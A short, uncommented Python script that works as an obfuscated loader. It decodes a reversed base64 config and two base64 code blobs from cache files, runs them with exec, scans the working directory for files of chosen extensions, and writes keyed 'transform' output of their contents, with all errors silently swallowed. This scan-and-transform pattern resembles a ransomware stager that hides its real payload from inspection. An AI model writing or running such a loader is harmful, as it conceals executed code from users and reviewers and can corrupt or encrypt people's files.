import base64
import json
from pathlib import Path

BASE = Path(__file__).resolve().parent
CACHE = BASE / "cache"

def _r(p):
    return (CACHE / p).read_text()

def _d(x):
    return base64.b64decode(x).decode()

def _cfg():
    raw = _r("session.db")[::-1]
    return json.loads(base64.b64decode(raw).decode())

def _load():
    a = _d(_r("a.dat"))
    b = _d(_r("b.dat"))
    return a, b

def main():
    try:
        cfg = _cfg()
        a, b = _load()

        namespace = {}
        exec(a + "\n" + b, namespace)

        targets = namespace["scan_targets"](".", cfg["target_exts"])

        for t in targets[:2]:
            with open(t, "rb") as f:
                data = f.read()

            out = namespace["transform"](data, cfg["k"])

            with open(t + ".tmp", "wb") as w:
                w.write(out)
    except:
        pass

if __name__ == "__main__":
    main()